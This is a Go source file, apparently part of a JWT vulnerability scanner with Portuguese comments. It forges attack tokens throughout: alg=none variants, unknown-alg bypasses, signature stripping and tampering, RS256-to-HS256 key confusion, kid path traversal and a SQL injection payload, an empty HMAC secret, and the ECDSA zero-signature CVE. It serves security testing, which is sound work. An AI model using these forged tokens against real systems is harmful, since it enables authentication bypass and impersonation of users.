package main

import (
	"crypto/hmac"
	"crypto/sha256"
	"crypto/sha512"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"hash"
	"strings"
)

type token struct {
	Bruto                      string
	Cabecalho                  map[string]any
	Corpo                      map[string]any
	CabB64, CorpoB64, AssinB64 string
}

func b64dec(s string) ([]byte, error) { return base64.RawURLEncoding.DecodeString(s) }
func b64enc(b []byte) string          { return base64.RawURLEncoding.EncodeToString(b) }

func decodificar(bruto string) (*token, error) {
	bruto = strings.TrimSpace(bruto)
	bruto = strings.TrimPrefix(bruto, "Bearer ")
	bruto = strings.TrimPrefix(bruto, "bearer ")
	partes := strings.Split(bruto, ".")
	if len(partes) != 3 {
		return nil, fmt.Errorf("não é um JWT: esperava 3 partes separadas por ponto, veio %d", len(partes))
	}
	t := &token{Bruto: bruto, CabB64: partes[0], CorpoB64: partes[1], AssinB64: partes[2]}
	cab, err := b64dec(partes[0])
	if err != nil {
		return nil, fmt.Errorf("cabeçalho não é base64url: %v", err)
	}
	if err := json.Unmarshal(cab, &t.Cabecalho); err != nil {
		return nil, fmt.Errorf("cabeçalho não é JSON: %v", err)
	}
	corpo, err := b64dec(partes[1])
	if err != nil {
		return nil, fmt.Errorf("payload não é base64url: %v", err)
	}
	json.Unmarshal(corpo, &t.Corpo)
	return t, nil
}

func (t *token) alg() string {
	if v, ok := t.Cabecalho["alg"].(string); ok {
		return v
	}
	return ""
}

func assinarHMAC(alg, cab, corpo, segredo string) (string, bool) {
	var h func() hash.Hash
	switch strings.ToUpper(alg) {
	case "HS256":
		h = sha256.New
	case "HS384":
		h = sha512.New384
	case "HS512":
		h = sha512.New
	default:
		return "", false
	}
	m := hmac.New(h, []byte(segredo))
	m.Write([]byte(cab + "." + corpo))
	return b64enc(m.Sum(nil)), true
}

func (t *token) confereHMAC(segredo string) bool {
	esperado, ok := assinarHMAC(t.alg(), t.CabB64, t.CorpoB64, segredo)
	if !ok {
		return false
	}
	return hmac.Equal([]byte(esperado), []byte(t.AssinB64))
}

func remontar(cabJSON, corpoJSON map[string]any, assin string) (string, error) {
	c, err := json.Marshal(cabJSON)
	if err != nil {
		return "", err
	}
	p, err := json.Marshal(corpoJSON)
	if err != nil {
		return "", err
	}
	return b64enc(c) + "." + b64enc(p) + "." + assin, nil
}

func copiaMapa(m map[string]any) map[string]any {
	out := make(map[string]any, len(m))
	for k, v := range m {
		out[k] = v
	}
	return out
}

type variante struct {
	Nome    string
	Token   string
	Porque  string
	Ftype   string
	Sev     string
	Detalhe string
}

func forjar(t *token, chavePub string) []variante {
	var out []variante

	for _, none := range []string{"none", "None", "NONE", "nOnE"} {
		cab := copiaMapa(t.Cabecalho)
		cab["alg"] = none
		if tk, err := remontar(cab, t.Corpo, ""); err == nil {
			out = append(out, variante{
				Nome:   "alg=" + none,
				Token:  tk,
				Porque: "o servidor aceitou um token SEM assinatura",
				Ftype:  "jwt-alg-none", Sev: "crit",
				Detalhe: "a biblioteca aceitou `alg: " + none + "`, que desliga a verificação. " +
					"Qualquer pessoa forja qualquer claim, inclusive papel e id de usuário. " +
					"As quatro grafias existem porque a comparação do servidor costuma ser " +
					"sensível a maiúscula, e `nOnE` passa onde `none` é bloqueado.",
			})
		}
	}

	for _, alg := range []string{"", "jwtprobe", "HS256 "} {
		cab := copiaMapa(t.Cabecalho)
		cab["alg"] = alg
		mostra := alg
		if mostra == "" {
			mostra = "(vazio)"
		}
		if tk, err := remontar(cab, t.Corpo, ""); err == nil {
			out = append(out, variante{
				Nome:   "alg desconhecido " + mostra,
				Token:  tk,
				Porque: "o servidor aceitou um alg que não reconhece, sem verificar a assinatura",
				Ftype:  "jwt-alg-desconhecido", Sev: "crit",
				Detalhe: "`alg: " + mostra + "` não é um algoritmo válido; uma biblioteca que trata alg " +
					"desconhecido caindo no caminho padrão pula a verificação (CVE-2026-23993). " +
					"Generaliza o alg=none — não precisa da palavra 'none' nem que ela passe pela blocklist.",
			})
		}
	}

	if len(t.AssinB64) > 0 {
		ruim := t.AssinB64[:len(t.AssinB64)-1] + trocarUltimo(t.AssinB64)
		out = append(out, variante{
			Nome:   "assinatura adulterada",
			Token:  t.CabB64 + "." + t.CorpoB64 + "." + ruim,
			Porque: "o servidor aceitou um token com a assinatura alterada",
			Ftype:  "jwt-sem-verificacao", Sev: "crit",
			Detalhe: "um byte da assinatura foi trocado e o token continuou valendo: " +
				"a aplicação DECODIFICA o JWT sem verificá-lo. É a falha mais grave da " +
				"classe e a mais fácil de escrever sem querer (`jwt.decode(t)` em vez de " +
				"`jwt.decode(t, chave, algorithms=[...])`).",
		})
	}

	out = append(out, variante{
		Nome:   "assinatura vazia",
		Token:  t.CabB64 + "." + t.CorpoB64 + ".",
		Porque: "o servidor aceitou um token com a assinatura vazia",
		Ftype:  "jwt-sem-verificacao", Sev: "crit",
		Detalhe: "a assinatura foi removida mantendo o `alg` original — passa em " +
			"implementação que trata assinatura vazia como 'nada a verificar'.",
	})

	if chavePub != "" && strings.HasPrefix(strings.ToUpper(t.alg()), "RS") {
		cab := copiaMapa(t.Cabecalho)
		cab["alg"] = "HS256"
		c, _ := json.Marshal(cab)
		p, _ := json.Marshal(t.Corpo)
		cb, pb := b64enc(c), b64enc(p)
		if assin, ok := assinarHMAC("HS256", cb, pb, chavePub); ok {
			out = append(out, variante{
				Nome:   "confusão RS256→HS256 (assinado com a chave pública)",
				Token:  cb + "." + pb + "." + assin,
				Porque: "o servidor verificou HMAC usando a CHAVE PÚBLICA como segredo",
				Ftype:  "jwt-confusao-algoritmo", Sev: "crit",
				Detalhe: "o token original era RS256; este é HS256 assinado com o conteúdo " +
					"literal da chave pública. Aceitar isso significa que o servidor escolhe o " +
					"algoritmo pelo que o TOKEN diz, e a chave pública — que é pública — vira " +
					"o segredo de assinatura.",
			})
		}
	}

	if _, tem := t.Cabecalho["kid"]; tem {
		forjaKid := func(nome, kidVal, segredo, ftype, detalhe, porque string) {
			cab := copiaMapa(t.Cabecalho)
			cab["alg"] = "HS256"
			cab["kid"] = kidVal
			c, _ := json.Marshal(cab)
			p, _ := json.Marshal(t.Corpo)
			cb, pb := b64enc(c), b64enc(p)
			if assin, ok := assinarHMAC("HS256", cb, pb, segredo); ok {
				out = append(out, variante{
					Nome: nome, Token: cb + "." + pb + "." + assin,
					Porque: porque, Ftype: ftype, Sev: "crit", Detalhe: detalhe,
				})
			}
		}
		for _, caminho := range []string{"../../../../../../../../dev/null", "/dev/null"} {
			forjaKid("kid → "+caminho+" (chave vazia)", caminho, "", "jwt-kid-traversal",
				"o `kid` virou caminho de arquivo: apontado para /dev/null a chave é vazia, e este token é "+
					"HS256 assinado com segredo vazio. Se bater, o servidor escolhe a chave pelo caminho que o TOKEN dita.",
				"o servidor leu "+caminho+" como chave (vazia) e o HMAC de segredo vazio bateu")
		}
		forjaKid("kid SQLi (UNION SELECT)", "nada' UNION SELECT 'jwtprobe'-- -", "jwtprobe", "jwt-kid-sqli",
			"o `kid` foi interpolado numa consulta SQL: o UNION SELECT devolve a string 'jwtprobe' como chave, e "+
				"este token é HS256 assinado com 'jwtprobe'. Aceitar prova a injeção (pré-autenticação) e a forja.",
			"a consulta SQL do kid devolveu 'jwtprobe' como chave e o HMAC bateu")
	}

	{
		cab := copiaMapa(t.Cabecalho)
		cab["alg"] = "HS256"
		c, _ := json.Marshal(cab)
		p, _ := json.Marshal(t.Corpo)
		cb, pb := b64enc(c), b64enc(p)
		if assin, ok := assinarHMAC("HS256", cb, pb, ""); ok {
			out = append(out, variante{
				Nome:   "segredo HMAC vazio",
				Token:  cb + "." + pb + "." + assin,
				Porque: "o servidor verificou HMAC com segredo VAZIO",
				Ftype:  "jwt-segredo-vazio", Sev: "crit",
				Detalhe: "este token é HS256 assinado com a string vazia. Aceitar significa que a " +
					"aplicação roda com o segredo não configurado (\"\") — CVE-2019-20933 e afins.",
			})
		}
	}

	{
		cab := copiaMapa(t.Cabecalho)
		cab["alg"] = "ES256"
		c, _ := json.Marshal(cab)
		p, _ := json.Marshal(t.Corpo)
		cb, pb := b64enc(c), b64enc(p)
		out = append(out, variante{
			Nome:   "psychic signature (ES256 r=s=0)",
			Token:  cb + "." + pb + "." + b64enc(make([]byte, 64)),
			Porque: "o servidor aceitou uma assinatura ECDSA inteira de zeros",
			Ftype:  "jwt-psychic-signature", Sev: "crit",
			Detalhe: "CVE-2022-21449: Java 15–18 aceitam assinatura ECDSA com r=s=0. Este token é " +
				"ES256 com os 64 bytes da assinatura zerados. Só vale se o alvo verifica ES* em Java vulnerável.",
		})
	}

	return out
}

func trocarUltimo(s string) string {
	if s == "" {
		return "A"
	}
	if s[len(s)-1] == 'A' {
		return "B"
	}
	return "A"
}

type aviso struct {
	Titulo  string
	Detalhe string
	Sev     string
	Ftype   string
}

func revisarClaims(t *token) []aviso {
	var out []aviso
	if _, tem := t.Corpo["exp"]; !tem {
		out = append(out, aviso{
			Titulo: "JWT sem `exp`", Sev: "low", Ftype: "jwt-sem-expiracao",
			Detalhe: "o token não tem prazo de validade: uma sessão vazada vale para sempre, " +
				"e revogar exige lista negra do lado do servidor (que quase nunca existe).",
		})
	}
	for _, k := range []string{"jku", "x5u"} {
		if v, tem := t.Cabecalho[k]; tem {
			out = append(out, aviso{
				Titulo: "JWT com `" + k + "` no cabeçalho", Sev: "med", Ftype: "jwt-chave-remota",
				Detalhe: fmt.Sprintf("`%s: %v` faz o servidor BUSCAR a chave numa URL que vem "+
					"dentro do token. Se o domínio não for validado, você aponta para um servidor "+
					"seu e assina o que quiser — teste com o oobcatch do outro lado.", k, v),
			})
		}
	}
	if v, tem := t.Cabecalho["kid"]; tem {
		s := fmt.Sprint(v)
		if strings.ContainsAny(s, "/\\") || strings.Contains(s, "..") {
			out = append(out, aviso{
				Titulo: "JWT com `kid` parecido com caminho de arquivo", Sev: "med",
				Ftype: "jwt-kid-caminho",
				Detalhe: fmt.Sprintf("`kid: %q` é usado para escolher a chave. Quando vira caminho "+
					"de arquivo, `../../dev/null` (conteúdo vazio) ou um arquivo de conteúdo "+
					"conhecido viram o segredo — e quando vira consulta SQL, é injeção.", s),
			})
		}
	}
	return out
}
